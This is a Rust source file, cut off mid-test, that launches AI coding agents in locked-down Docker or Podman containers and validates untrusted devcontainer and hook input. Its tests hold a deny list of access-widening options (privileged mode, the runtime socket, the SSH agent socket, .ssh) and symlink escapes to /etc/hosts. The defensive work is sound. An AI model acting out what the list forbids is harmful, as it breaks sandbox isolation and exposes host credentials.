//! Agents in an isolated container: the tab's terminal runs `docker run` or `podman run` instead of a
//! local shell, so the agent sees only the workspace folder.
//!
//! Isolation: only the workspace is mounted (read-write), plus a named volume as the container home that
//! keeps the agent's own login. No host home, SSH agent or runtime socket. All capabilities dropped,
//! no-new-privileges, and the host uid so files keep their owner.
//!
//! `.devcontainer/devcontainer.json` is repository content and is not trusted: only `image` and
//! `build.dockerfile`/`build.context` are read. Lifecycle commands, mounts, run arguments, privileges,
//! capabilities, features and environment from the file are never used.

use std::path::{Component, Path, PathBuf};

use crate::sessions::shell_quote;

/// Where the workspace and the container home are mounted.
pub const WORKSPACE: &str = "/workspace";
pub const HOME: &str = "/home/cozzle";
/// Where the static Linux hook forwarder is mounted read-only.
pub const HOOK: &str = "/opt/cozzle/cozzle-hook";
/// Where a Linux host's per-tab app socket is mounted.
pub const SOCKET: &str = "/run/cozzle.sock";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Runtime {
    Docker,
    Podman,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Found {
    pub runtime: Runtime,
    pub program: PathBuf,
}

impl Runtime {
    /// The name the container reaches the host by. Both forward it to the host's loopback on macOS.
    pub fn host_alias(self) -> &'static str {
        match self {
            Runtime::Docker => "host.docker.internal",
            Runtime::Podman => "host.containers.internal",
        }
    }
}

/// Podman run by a normal user is rootless, so it is preferred when both exist.
pub fn pick(podman: Option<PathBuf>, docker: Option<PathBuf>, root: bool) -> Option<Found> {
    let podman = podman.map(|program| Found { runtime: Runtime::Podman, program });
    let docker = docker.map(|program| Found { runtime: Runtime::Docker, program });
    if root { docker.or(podman) } else { podman.or(docker) }
}

#[cfg(test)]
thread_local! {
    /// The runtime a test on this thread pretends is installed (`Some(None)`: none), so a test never
    /// depends on a real docker or podman.
    pub static TEST_RUNTIME: std::cell::RefCell<Option<Option<Found>>> = const { std::cell::RefCell::new(None) };
}

/// The container runtime on PATH or in a common install folder. Unix only: the launch goes through `sh`.
#[cfg(unix)]
pub fn detect() -> Option<Found> {
    #[cfg(test)]
    if let Some(found) = TEST_RUNTIME.with_borrow(Clone::clone) {
        return found;
    }
    let root = crate::pty_proto::my_uid() == 0;
    pick(crate::agent_bin::find("podman"), crate::agent_bin::find("docker"), root)
}

#[cfg(not(unix))]
pub fn detect() -> Option<Found> {
    None
}

/// Image references: registry, path, tag and digest characters only, never an option.
pub fn image_ok(image: &str) -> bool {
    !image.is_empty()
        && image.len() <= 255
        && !image.starts_with('-')
        && image
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/' | ':' | '@'))
}

/// A host path for `--mount`: absolute, no characters that end or quote a mount field.
fn mount_path_ok(path: &Path) -> bool {
    let Some(text) = path.to_str() else {
        return false;
    };
    path.is_absolute()
        && !text.chars().any(|c| c.is_control() || matches!(c, ',' | '"' | '\''))
        && path.components().all(|c| !matches!(c, Component::ParentDir | Component::CurDir))
}

fn env_ok(key: &str, value: &str) -> bool {
    key.chars().next().is_some_and(|c| c.is_ascii_uppercase() || c == '_')
        && key.chars().all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
        && !value.chars().any(|c| c == '\0' || c == '\n' || c == '\r')
}

/// FNV-1a: stable across builds, unlike the std hasher.
pub fn key(text: &str) -> String {
    let hash = text
        .bytes()
        .fold(0xcbf29ce484222325u64, |h, b| (h ^ b as u64).wrapping_mul(0x100000001b3));
    format!("{hash:016x}")
}

/// The config volume of a workspace (worktrees use their repository, so one login covers them).
pub fn volume_name(repo: &Path) -> String {
    format!("cozzle-home-{}", key(&repo.to_string_lossy()))
}

/// Everything one `run` needs.
pub struct Spec<'a> {
    pub runtime: Runtime,
    pub name: &'a str,
    pub image: &'a str,
    pub workspace: &'a Path,
    /// The user's home: the workspace may not be it or contain it.
    pub home: Option<&'a Path>,
    pub volume: &'a str,
    pub uid: u32,
    pub gid: u32,
    pub network: bool,
    pub env: &'a [(String, String)],
    /// The static Linux hook forwarder (`container-hook`), mounted read-only.
    pub hook: Option<&'a Path>,
    /// The tab's app socket (Linux hosts), mounted at `SOCKET`.
    pub socket: Option<&'a Path>,
    /// Git data mounts for the workspace (`git_mounts`).
    pub git: &'a GitMounts,
    /// The line the container shell runs first.
    pub command: &'a str,
}

/// The shell that runs the agent line, then stays open as a shell.
fn shell_line(command: &str) -> String {
    format!("{command}; command -v bash >/dev/null 2>&1 && exec bash -l; exec sh -l")
}

/// Arguments after the runtime program for the agent's container. Errors are locale keys.
pub fn run_args(spec: &Spec) -> Result<Vec<String>, &'static str> {
    if !image_ok(spec.image) {
        return Err("container.error.image");
    }
    let workspace = spec.workspace;
    if !mount_path_ok(workspace)
        || workspace.parent().is_none()
        || spec.home.is_some_and(|home| home.starts_with(workspace))
    {
        return Err("container.error.path");
    }
    let git = spec.git;
    let extra = [spec.hook, spec.socket, git.common.as_deref()];
    if extra.iter().flatten().any(|p| !mount_path_ok(p))
        || git.read_only.iter().any(|(src, dst, _)| !mount_path_ok(src) || !mount_path_ok(Path::new(dst)))
        || git
            .common
            .as_deref()
            .is_some_and(|c| spec.home.is_some_and(|home| home.starts_with(c)))
    {
        return Err("container.error.path");
    }
    if spec.env.iter().any(|(k, v)| !env_ok(k, v)) {
        return Err("container.error.env");
    }
    let s = |t: &str| t.to_owned();
    let mut args = vec![
        s("run"),
        s("--rm"),
        s("-it"),
        format!("--name={}", spec.name),
        s("--hostname=cozzle"),
        s("--cap-drop=ALL"),
        s("--security-opt=no-new-privileges"),
        format!("--user={}:{}", spec.uid, spec.gid),
        format!("--workdir={WORKSPACE}"),
        format!(
            "--mount=type=bind,src={},dst={WORKSPACE}",
            workspace.display()
        ),
    ];
    match spec.runtime {
        // Rootless podman maps the host uid to itself; `:U` hands the new volume to that user.
        Runtime::Podman => {
            args.push(s("--userns=keep-id"));
            args.push(format!("--volume={}:{HOME}:U", spec.volume));
        }
        Runtime::Docker => args.push(format!("--mount=type=volume,src={},dst={HOME}", spec.volume)),
    }
    // A linked worktree's repository git dir, read-only at the path the worktree's pointer names.
    if let Some(common) = &git.common {
        args.push(format!(
            "--mount=type=bind,src={0},dst={0},readonly",
            common.display()
        ));
    }
    // Read-only over the read-write mounts: what the host's own git would run or follow.
    for (src, dst, _) in &git.read_only {
        args.push(format!(
            "--mount=type=bind,src={},dst={dst},readonly",
            src.display()
        ));
    }
    if let Some(hook) = spec.hook {
        args.push(format!(
            "--mount=type=bind,src={},dst={HOOK},readonly",
            hook.display()
        ));
    }
    if let Some(socket) = spec.socket {
        args.push(format!(
            "--mount=type=bind,src={},dst={SOCKET}",
            socket.display()
        ));
    }
    if !spec.network {
        args.push(s("--network=none"));
    }
    for (k, v) in [("HOME", HOME), ("TERM", "xterm-256color"), ("COZZLE_CONTAINER", "1")]
        .iter()
        .map(|(k, v)| (*k, *v))
        .chain(spec.env.iter().map(|(k, v)| (k.as_str(), v.as_str())))
    {
        // Always `KEY=VALUE`: a bare `-e KEY` would copy the host's value.
        args.push(format!("--env={k}={v}"));
    }
    args.extend([
        s("--entrypoint=/bin/sh"),
        s("--"),
        s(spec.image),
        s("-c"),
        shell_line(spec.command),
    ]);
    Ok(args)
}

/// Docker creates a new named volume owned by root: give it to the host uid once, with only CHOWN,
/// no network and nothing else mounted.
pub fn chown_args(volume: &str, image: &str, uid: u32, gid: u32) -> Vec<String> {
    [
        "run",
        "--rm",
        "--network=none",
        "--cap-drop=ALL",
        "--cap-add=CHOWN",
        "--security-opt=no-new-privileges",
        "--user=0:0",
        "--entrypoint=chown",
    ]
    .iter()
    .map(|a| (*a).to_owned())
    .chain([
        format!("--mount=type=volume,src={volume},dst=/h"),
        "--".to_owned(),
        image.to_owned(),
        format!("{uid}:{gid}"),
        "/h".to_owned(),
    ])
    .collect()
}

/// `build` arguments for a devcontainer Dockerfile the user agreed to build. `ignore`: the list of what to leave out
/// that the program has to be told (`Build::with_copy`).
pub fn build_args(build: &Build, tag: &str, ignore: Option<&Path>) -> Vec<String> {
    let mut args =
        vec!["build".to_owned(), format!("--file={}", build.dockerfile.display()), format!("--tag={tag}")];
    args.extend(ignore.map(|list| format!("--ignorefile={}", list.display())));
    args.extend(["--".to_owned(), build.context.display().to_string()]);
    args
}

/// The `sh -c` text that runs each step in order and becomes the last one. Every word is quoted.
pub fn script(program: &Path, steps: &[Vec<String>]) -> String {
    let program = shell_quote(&program.to_string_lossy());
    let line = |args: &Vec<String>| {
        std::iter::once(program.clone())
            .chain(args.iter().map(|a| shell_quote(a)))
            .collect::<Vec<_>>()
            .join(" ")
    };
    let (last, before) = steps.split_last().expect("at least the run step");
    let mut out: Vec<String> = before.iter().map(line).collect();
    out.push(format!("exec {}", line(last)));
    out.join(" && ")
}

/// Claude Code events whose hooks go to the app; `PermissionRequest` waits for the user's answer.
const HOOK_EVENTS: &[&str] = &[
    "UserPromptSubmit",
    "PreToolUse",
    "PostToolUse",
    "Notification",
    "Stop",
    "SessionStart",
    "SessionEnd",
    "SubagentStop",
];

/// The agent line inside the container. With the hook forwarder, Claude Code gets cozzle's state and
/// permission hooks through `--settings` (merged with the user's own). `agent` comes from the table.
pub fn agent_line(agent: &str, hooks: bool) -> String {
    if !hooks || agent != crate::agent_cli::CLAUDE {
        return agent.to_owned();
    }
    let handler = |timeout: u64| {
        serde_json::json!([{ "hooks": [{ "type": "command", "command": HOOK, "timeout": timeout }] }])
    };
    let mut map = serde_json::Map::new();
    for event in HOOK_EVENTS {
        map.insert((*event).to_owned(), handler(5));
    }
    map.insert("PermissionRequest".to_owned(), handler(24 * 3600));
    let settings = serde_json::json!({ "hooks": map });
    format!("{agent} --settings {}", shell_quote(&settings.to_string()))
}

/// The forwarder built for this machine's architecture: next to the app, or in the bundle's Resources.
pub fn hook_binary() -> Option<PathBuf> {
    let name = format!("cozzle-hook-linux-{}", std::env::consts::ARCH);
    let exe = std::env::current_exe().ok()?;
    let dir = exe.parent()?;
    [dir.join(&name), dir.join("../Resources").join(&name)]
        .into_iter()
        .filter_map(|p| std::fs::canonicalize(p).ok())
        .find(|p| p.is_file())
}

/// Git data the container may read. All of it is read-only: anything the container could write there
/// (config, hooks, attributes, `commondir`, submodule and worktree metadata) is trusted by the host's
/// own git later. The agent commits from the host, not inside the container.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct GitMounts {
    /// A linked worktree's repository git dir, mounted read-only at its own path.
    pub common: Option<PathBuf>,
    /// (host path, container path, is a folder).
    pub read_only: Vec<(PathBuf, String, bool)>,
}

/// The git mounts for `root`. `origin` is the repository of a worktree cozzle made; only then is the
/// repository's git dir mounted, and only when the worktree's pointer really leads into it.
pub fn git_mounts(root: &Path, origin: Option<&Path>) -> Result<GitMounts, &'static str> {
    let dot = root.join(".git");
    let Ok(meta) = std::fs::symlink_metadata(&dot) else {
        return Ok(GitMounts::default());
    };
    let inside = |rel: &str| format!("{WORKSPACE}/.git{rel}");
    let mut out = GitMounts::default();
    if meta.is_dir() {
        out.read_only.push((dot, inside(""), true));
        return Ok(out);
    }
    if !meta.is_file() {
        return Ok(out);
    }
    out.read_only.push((dot.clone(), inside(""), false));
    let Some(origin) = origin else {
        return Ok(out);
    };
    let text = std::fs::read_to_string(&dot).map_err(|_| "container.error.path")?;
    let Some(gitdir) = text
        .lines()
        .next()
        .and_then(|l| l.strip_prefix("gitdir: "))
        .map(|p| PathBuf::from(p.trim()))
        .filter(|p| p.is_absolute())
    else {
        return Ok(out);
    };
    let Some(common) = gitdir
        .parent()
        .filter(|w| w.file_name().is_some_and(|n| n == "worktrees"))
        .and_then(Path::parent)
        .map(Path::to_path_buf)
    else {
        return Ok(out);
    };
    // The pointer is repository content: follow it only into the recorded repository's own git dir.
    let real = |p: &Path| std::fs::canonicalize(p).ok();
    let origin_git = origin.join(".git");
    let plain_dir = std::fs::symlink_metadata(&origin_git).is_ok_and(|m| m.is_dir());
    if !plain_dir || real(&common).is_none() || real(&common) != real(&origin_git) {
        return Ok(out);
    }
    out.common = Some(common);
    Ok(out)
}

/// Creates missing read-only paths as empty placeholders, so the container cannot create them either.
/// A link is refused: a bind mount would follow it out of the repository.
pub fn prepare_git(mounts: &GitMounts) -> Result<(), &'static str> {
    for (path, _, dir) in &mounts.read_only {
        match std::fs::symlink_metadata(path) {
            Ok(meta) if meta.file_type().is_symlink() || meta.is_dir() != *dir => {
                return Err("container.error.path");
            }
            Ok(_) => {}
            Err(_) if *dir => std::fs::create_dir(path).map_err(|_| "container.error.path")?,
            Err(_) => {
                std::fs::OpenOptions::new()
                    .write(true)
                    .create_new(true)
                    .open(path)
                    .map_err(|_| "container.error.path")?;
            }
        }
    }
    Ok(())
}

/// `rm -f` stops and removes the container; the config volume stays.
pub fn remove(program: &Path, name: &str) {
    let child = crate::background::command(program)
        .args(["rm", "-f", "--", name])
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn();
    if let Ok(mut child) = child {
        std::thread::spawn(move || child.wait());
    }
}

/// The message key for a container terminal that ended abnormally. 125-127 come from the runtime itself.
pub fn exit_key(code: Option<i32>) -> &'static str {
    match code {
        Some(125..=127) => "container.error.start",
        _ => "container.error.closed",
    }
}

/// A container tab's runtime state. Dropping it removes the container and ends its hook token.
pub struct Running {
    pub program: PathBuf,
    pub name: String,
    /// The `sh -c` text the terminal runs.
    pub script: String,
    pub token: Option<String>,
    /// The tab's hook records (`state_dir`).
    pub state: Option<PathBuf>,
    /// The tab's app socket and the flag that stops its relay.
    pub socket: Option<(PathBuf, std::sync::Arc<std::sync::atomic::AtomicBool>)>,
}

impl Drop for Running {
    fn drop(&mut self) {
        remove(&self.program, &self.name);
        if let Some(token) = self.token.take() {
            crate::ipc::revoke(&token);
        }
        if let Some((path, stop)) = self.socket.take() {
            stop.store(true, std::sync::atomic::Ordering::Relaxed);
            let _ = std::fs::remove_file(path);
        }
        if let Some(dir) = self.state.take() {
            let _ = std::fs::remove_dir_all(dir);
        }
    }
}

/// Where a container tab's hook records and the copy of its Dockerfile live: a private folder of its own, so they never
/// mix with host sessions (whose records the app finds by process id) or with another running app.
pub fn state_dir(tab: usize) -> Option<PathBuf> {
    Some(state_dirs()?.join(format!("{tab}-{}", std::process::id())))
}

fn state_dirs() -> Option<PathBuf> {
    Some(crate::sessions::statusline_dir()?.join("containers"))
}

/// Removes the state folders that a crashed app left.
pub fn sweep_state() {
    if let Some(all) = state_dirs() {
        sweep(&all, crate::pty_proto::alive);
    }
}

fn sweep(all: &Path, is_alive: impl Fn(u32) -> bool) {
    for entry in std::fs::read_dir(all).into_iter().flatten().flatten() {
        let name = entry.file_name();
        // One without a process id is from an older version.
        let app = name.to_str().and_then(|name| name.split_once('-')).and_then(|(_, pid)| pid.parse().ok());
        if !app.is_some_and(&is_alive) {
            let _ = std::fs::remove_dir_all(entry.path());
        }
    }
}

/// The state the tab's container agent last reported, if any.
pub fn state_report(tab: usize) -> Option<crate::agent_state::Report> {
    crate::agent_state::read_only_records(&state_dir(tab)?)
}

/// Hook events the container may report.
const HOOK_INPUT_EVENTS: &[&str] = &[
    "UserPromptSubmit",
    "PreToolUse",
    "PostToolUse",
    "Notification",
    "Stop",
    "SessionStart",
    "SessionEnd",
    "SubagentStop",
    "PermissionRequest",
];
const HOOK_INPUT_MAX: usize = 256 * 1024;

/// A hook event from a container, reduced to the fields the app uses, each checked. The container is
/// untrusted: paths (transcript, working folder) are dropped, since they would name host files, and
/// tool details are kept only where a permission card or its settling needs them.
pub fn hook_input(text: &str) -> Option<serde_json::Value> {
    use serde_json::Value;
    if text.len() > HOOK_INPUT_MAX {
        return None;
    }
    let input: Value = serde_json::from_str(text).ok()?;
    let event = input["hook_event_name"].as_str().filter(|e| HOOK_INPUT_EVENTS.contains(e))?;
    let id = |v: &Value| v.as_str().filter(|s| s.len() <= 128 && crate::sessions::safe_id(s)).map(Value::from);
    let short = |v: &Value, max: usize| {
        v.as_str()
            .map(|s| Value::from(s.chars().filter(|c| !c.is_control() || *c == '\n').take(max).collect::<String>()))
    };
    let mut out = serde_json::Map::new();
    out.insert("hook_event_name".into(), event.into());
    out.insert("session_id".into(), id(&input["session_id"])?);
    for (key, value) in [
        ("agent_id", id(&input["agent_id"])),
        ("source", short(&input["source"], 32)),
        ("notification_type", short(&input["notification_type"], 64)),
        ("message", short(&input["message"], 2000)),
        ("last_assistant_message", short(&input["last_assistant_message"], 2000)),
    ] {
        if let Some(value) = value {
            out.insert(key.into(), value);
        }
    }
    if let Some(tasks) = input["background_tasks"].as_array() {
        let tasks: Vec<Value> = tasks
            .iter()
            .take(64)
            .filter_map(|t| {
                let (kind, title) = (short(&t["type"], 32)?, short(&t["description"], 200));
                Some(serde_json::json!({ "type": kind, "id": id(&t["id"]), "description": title }))
            })
            .collect();
        out.insert("background_tasks".into(), tasks.into());
    }
    if matches!(event, "PermissionRequest" | "PostToolUse") {
        if let Some(tool) = short(&input["tool_name"], 128) {
            out.insert("tool_name".into(), tool);
        }
        if input["tool_input"].is_object() {
            out.insert("tool_input".into(), input["tool_input"].clone());
        }
    }
    Some(Value::Object(out))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Build {
    pub dockerfile: PathBuf,
    pub context: PathBuf,
}

impl Build {
    /// The real file it builds from, a hash of its content and that content. What the context holds is not covered.
    pub fn recipe(&self, root: &Path) -> Result<(PathBuf, String, Vec<u8>), String> {
        let (real, text) = read_inside(root, &self.dockerfile)?;
        Ok((real, crate::file_ops::content_id(&text), text))
    }

    /// The same build from a copy of the Dockerfile that holds `text`, in the private folder `dir`. The context stays,
    /// so that `COPY` finds the files of the repository `root`. Also the list of what to leave out for `build_args`.
    pub fn with_copy(
        &self,
        text: &[u8],
        dir: &Path,
        root: &Path,
        runtime: Runtime,
    ) -> Result<(Self, Option<PathBuf>), &'static str> {
        const NAME: &str = "Dockerfile";
        let build = Self { dockerfile: write_copy(dir, NAME, text)?, context: self.context.clone() };
        // What a Dockerfile alone leaves out stands beside it. Docker looks beside the copy too. Podman may look only
        // in the context, so it is told; of two lists it takes the first one here.
        let kinds: &[&str] = match runtime {
            Runtime::Docker => &[".dockerignore"],
            Runtime::Podman => &[".containerignore", ".dockerignore"],
        };
        let beside = |kind: &str| {
            let mut path = self.dockerfile.clone().into_os_string();
            path.push(kind);
            PathBuf::from(path)
        };
        let is_missing = |path: &Path| {
            std::fs::symlink_metadata(path).is_err_and(|e| e.kind() == std::io::ErrorKind::NotFound)
        };
        let Some(kind) = kinds.iter().find(|kind| !is_missing(&beside(kind))) else {
            return Ok((build, None));
        };
        // Without it, files that the repository leaves out would go into the build.
        let (_, list) = read_inside(root, &beside(kind)).map_err(|_| "container.error.path")?;
        let list = write_copy(dir, &format!("{NAME}{kind}"), &list)?;
        Ok((build, (runtime == Runtime::Podman).then_some(list)))
    }
}

/// The real path of a small file in the repository `root`, and its content.
fn read_inside(root: &Path, path: &Path) -> Result<(PathBuf, Vec<u8>), String> {
    use std::io::Read as _;
    let real = dunce::canonicalize(path).map_err(|e| e.to_string())?;
    let root = dunce::canonicalize(root).map_err(|e| e.to_string())?;
    if !real.starts_with(root) || !real.is_file() {
        return Err(crate::i18n::tr("app.files.outside").to_owned());
    }
    let (file, mut text) = (std::fs::File::open(&real).map_err(|e| e.to_string())?, Vec::new());
    file.take(MAX_FILE + 1).read_to_end(&mut text).map_err(|e| e.to_string())?;
    if text.len() as u64 > MAX_FILE {
        return Err(format!("{} is too large", real.display()));
    }
    Ok((real, text))
}

/// Writes `text` to the file `name` in the private folder `dir` and reads it back.
fn write_copy(dir: &Path, name: &str, text: &[u8]) -> Result<PathBuf, &'static str> {
    crate::agent_state::write_private(dir, name, text);
    let copy = dir.join(name);
    let is_written = std::fs::read(&copy).is_ok_and(|written| written == text);
    is_written.then_some(copy).ok_or("container.error.path")
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Devcontainer {
    pub image: Option<String>,
    pub build: Option<Build>,
    /// Keys present in the file that cozzle never uses (lifecycle commands, mounts, run arguments, ...).
    pub ignored: Vec<String>,
}

/// Keys read from devcontainer.json. Everything else is ignored.
const READ_KEYS: &[&str] = &["image", "build", "name", "$schema"];
const MAX_FILE: u64 = 256 * 1024;

/// `<root>/.devcontainer/devcontainer.json`, when it is a plain small file.
pub fn devcontainer(root: &Path) -> Option<Devcontainer> {
    let dir = root.join(".devcontainer");
    let file = dir.join("devcontainer.json");
    let meta = std::fs::symlink_metadata(&file).ok()?;
    if !meta.is_file() || meta.len() > MAX_FILE {
        return None;
    }
    parse_devcontainer(&std::fs::read_to_string(&file).ok()?, root, &dir)
}

/// Parses devcontainer.json text (comments and trailing commas allowed). `dir` holds the file.
pub fn parse_devcontainer(text: &str, root: &Path, dir: &Path) -> Option<Devcontainer> {
    let value: serde_json::Value = serde_json::from_str(&strip_jsonc(text)).ok()?;
    let object = value.as_object()?;
    let image = object
        .get("image")
        .and_then(|i| i.as_str())
        .filter(|i| image_ok(i))
        .map(str::to_owned);
    let build = object.get("build").and_then(|b| {
        let dockerfile = inside(root, dir, b.get("dockerfile")?.as_str()?)?;
        let context = inside(root, dir, b.get("context").and_then(|c| c.as_str()).unwrap_or("."))?;
        (mount_path_ok(&dockerfile) && mount_path_ok(&context)).then_some(Build { dockerfile, context })
    });
    let mut ignored: Vec<String> = object
        .keys()
        .filter(|k| !READ_KEYS.contains(&k.as_str()))
        .cloned()
        .collect();
    if object.get("build").is_some_and(|b| b.get("args").is_some()) {
        ignored.push("build.args".to_owned());
    }
    ignored.sort();
    Some(Devcontainer { image, build, ignored })
}

/// `base/rel` when it stays inside `root`, lexically and after following links that exist.
fn inside(root: &Path, base: &Path, rel: &str) -> Option<PathBuf> {
    if rel.is_empty() || rel.chars().any(char::is_control) || Path::new(rel).is_absolute() {
        return None;
    }
    let mut out = PathBuf::new();
    for part in base.join(rel).components() {
        match part {
            Component::ParentDir => {
                out.pop();
            }
            Component::CurDir => {}
            other => out.push(other),
        }
    }
    if !out.starts_with(root) {
        return None;
    }
    // A link inside the repository must not send a folder outside it as build context.
    if let Ok(real) = std::fs::canonicalize(&out) {
        let real_root = std::fs::canonicalize(root).ok()?;
        if !real.starts_with(real_root) {
            return None;
        }
    }
    Some(out)
}

/// JSON with comments and trailing commas to plain JSON.
fn strip_jsonc(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    let mut in_string = false;
    while let Some(c) = chars.next() {
        if in_string {
            out.push(c);
            match c {
                '\\' => out.extend(chars.next()),
                '"' => in_string = false,
                _ => {}
            }
            continue;
        }
        match (c, chars.peek()) {
            ('"', _) => {
                in_string = true;
                out.push(c);
            }
            ('/', Some('/')) => {
                for c in chars.by_ref() {
                    if c == '\n' {
                        out.push('\n');
                        break;
                    }
                }
            }
            ('/', Some('*')) => {
                chars.next();
                let mut last = ' ';
                for c in chars.by_ref() {
                    if last == '*' && c == '/' {
                        break;
                    }
                    last = c;
                }
            }
            _ => out.push(c),
        }
    }
    // Drop a comma that only whitespace separates from a closing bracket (outside strings).
    let mut clean = String::with_capacity(out.len());
    let mut in_string = false;
    let mut escaped = false;
    let bytes: Vec<char> = out.chars().collect();
    for (i, &c) in bytes.iter().enumerate() {
        if in_string {
            clean.push(c);
            if escaped {
                escaped = false;
            } else if c == '\\' {
                escaped = true;
            } else if c == '"' {
                in_string = false;
            }
            continue;
        }
        if c == '"' {
            in_string = true;
        }
        if c == ','
            && bytes[i + 1..]
                .iter()
                .find(|c| !c.is_whitespace())
                .is_some_and(|c| matches!(c, '}' | ']'))
        {
            continue;
        }
        clean.push(c);
    }
    clean
}

#[cfg(test)]
mod tests {
    #[cfg(unix)]
    #[test]
    fn a_linked_dockerfile_counts_by_its_content() {
        let root = std::env::temp_dir().join(format!("cozzle-recipe-{}", std::process::id()));
        std::fs::create_dir_all(&root).expect("makes");
        std::fs::write(root.join("real"), "FROM a\n").expect("writes");
        std::os::unix::fs::symlink("real", root.join("Dockerfile")).expect("links");
        let build = super::Build { dockerfile: root.join("Dockerfile"), context: root.clone() };
        let (real, hash, text) = build.recipe(&root).expect("reads");
        assert!(real.ends_with("real"));
        std::fs::write(root.join("real"), "FROM b\n").expect("writes");
        let own = root.join("own");
        let copied = build.with_copy(&text, &own, &root, super::Runtime::Docker).expect("copies");
        assert_eq!(copied, (super::Build { dockerfile: own.join("Dockerfile"), context: root.clone() }, None));
        assert_eq!(std::fs::read(own.join("Dockerfile")).expect("reads"), b"FROM a\n");
        // A list that leads out of the repository is there but not read, so nothing is built.
        std::os::unix::fs::symlink("/etc/hosts", root.join("Dockerfile.dockerignore")).expect("links");
        for runtime in [super::Runtime::Docker, super::Runtime::Podman] {
            assert!(build.with_copy(&text, &own, &root, runtime).is_err(), "{runtime:?}");
        }
        assert_ne!(build.recipe(&root).expect("reads").1, hash);
        std::fs::remove_file(root.join("Dockerfile")).expect("removes");
        std::os::unix::fs::symlink("/etc/hosts", root.join("Dockerfile")).expect("links");
        assert!(build.recipe(&root).is_err(), "outside");
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn a_build_from_a_copy_leaves_out_what_the_repository_does() {
        let root = std::env::temp_dir().join(format!("cozzle-ignore-{}", std::process::id()));
        std::fs::create_dir_all(&root).expect("makes");
        let build = Build { dockerfile: root.join("Dockerfile"), context: root.clone() };
        let own = root.join("own");
        let args = |runtime| {
            let (copy, ignore) = build.with_copy(b"FROM a\n", &own, &root, runtime)?;
            Ok::<_, &str>(build_args(&copy, "t", ignore.as_deref()))
        };
        let expected = |list: Option<&str>| {
            let mut all = vec!["build".to_owned(), format!("--file={}", own.join("Dockerfile").display()), "--tag=t".into()];
            all.extend(list.map(|list| format!("--ignorefile={}", own.join(list).display())));
            all.extend(["--".into(), root.display().to_string()]);
            Ok(all)
        };
        let (docker, podman) = ("Dockerfile.dockerignore", "Dockerfile.containerignore");
        assert_eq!((args(Runtime::Docker), args(Runtime::Podman)), (expected(None), expected(None)));
        std::fs::write(root.join(docker), "secret\n").expect("writes");
        assert_eq!((args(Runtime::Docker), args(Runtime::Podman)), (expected(None), expected(Some(docker))));
        assert_eq!(std::fs::read(own.join(docker)).expect("Docker finds it there"), b"secret\n");
        std::fs::write(root.join(podman), "other\n").expect("writes");
        assert_eq!((args(Runtime::Docker), args(Runtime::Podman)), (expected(None), expected(Some(podman))));
        assert_eq!(std::fs::read(own.join(podman)).expect("copied"), b"other\n");
        std::fs::write(root.join(podman), vec![b'x'; MAX_FILE as usize + 1]).expect("writes");
        assert_eq!(args(Runtime::Podman), Err("container.error.path"), "too large to read");
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn the_state_of_a_crashed_app_goes_and_that_of_a_running_one_stays() {
        let all = std::env::temp_dir().join(format!("cozzle-states-{}", std::process::id()));
        for name in ["3-10", "3-11", "4"] {
            std::fs::create_dir_all(all.join(name)).expect("makes");
        }
        sweep(&all, |pid| pid == 10);
        let left: Vec<_> = std::fs::read_dir(&all).expect("reads").flatten().map(|e| e.file_name()).collect();
        assert_eq!(left, ["3-10"]);
        std::fs::remove_dir_all(&all).ok();
    }

    use super::*;

    static NO_GIT: GitMounts = GitMounts { common: None, read_only: Vec::new() };

    fn spec<'a>(workspace: &'a Path, env: &'a [(String, String)]) -> Spec<'a> {
        Spec {
            runtime: Runtime::Docker,
            name: "cozzle-7-1",
            image: "ghcr.io/acme/dev:1@sha256:abc",
            workspace,
            home: Some(Path::new("/Users/me")),
            volume: "cozzle-home-0123456789abcdef",
            uid: 501,
            gid: 20,
            network: true,
            env,
            hook: None,
            socket: None,
            git: &NO_GIT,
            command: "claude",
        }
    }

    // Fixtures use Unix host paths, which Windows does not read as absolute.
    #[cfg(unix)]
    #[test]
    fn run_args_are_exactly_the_isolated_set() {
        let env = vec![("COZZLE_TAB".to_owned(), "7".to_owned())];
        let args = run_args(&spec(Path::new("/Users/me/code/app"), &env)).unwrap();
        assert_eq!(
            args,
            [
                "run",
                "--rm",
                "-it",
                "--name=cozzle-7-1",
                "--hostname=cozzle",
                "--cap-drop=ALL",
                "--security-opt=no-new-privileges",
                "--user=501:20",
                "--workdir=/workspace",
                "--mount=type=bind,src=/Users/me/code/app,dst=/workspace",
                "--mount=type=volume,src=cozzle-home-0123456789abcdef,dst=/home/cozzle",
                "--env=HOME=/home/cozzle",
                "--env=TERM=xterm-256color",
                "--env=COZZLE_CONTAINER=1",
                "--env=COZZLE_TAB=7",
                "--entrypoint=/bin/sh",
                "--",
                "ghcr.io/acme/dev:1@sha256:abc",
                "-c",
                "claude; command -v bash >/dev/null 2>&1 && exec bash -l; exec sh -l",
            ]
        );
        // Nothing that widens access, ever.
        for bad in ["--privileged", "docker.sock", "SSH_AUTH_SOCK", ".ssh", "--cap-add", "/Users/me,"] {
            assert!(!args.iter().any(|a| a.contains(bad)), "{bad}");
        }
        // Without git data, hook or socket: only the workspace and the config volume.
        let mounts: Vec<_> = args.iter().filter(|a| a.starts_with("--mount") || a.starts_with("--volume")).collect();
        assert_eq!(mounts.len(), 2);
    }

    // Fixtures use Unix host paths, which Windows does not read as absolute.
    #[cfg(unix)]
    #[test]
    fn podman_network_and_bridge_options() {
        let mut s = spec(Path::new("/srv/app"), &[]);
        s.runtime = Runtime::Podman;
        s.network = false;
        s.hook = Some(Path::new("/opt/cozzle-app/cozzle-hook-linux-x86_64"));
        s.socket = Some(Path::new("/run/user/1000/cozzle/ct-7.sock"));
        let args = run_args(&s).unwrap();
        assert!(args.contains(&"--userns=keep-id".to_owned()));
        assert!(args.contains(&"--volume=cozzle-home-0123456789abcdef:/home/cozzle:U".to_owned()));
        assert!(args.contains(&"--network=none".to_owned()));
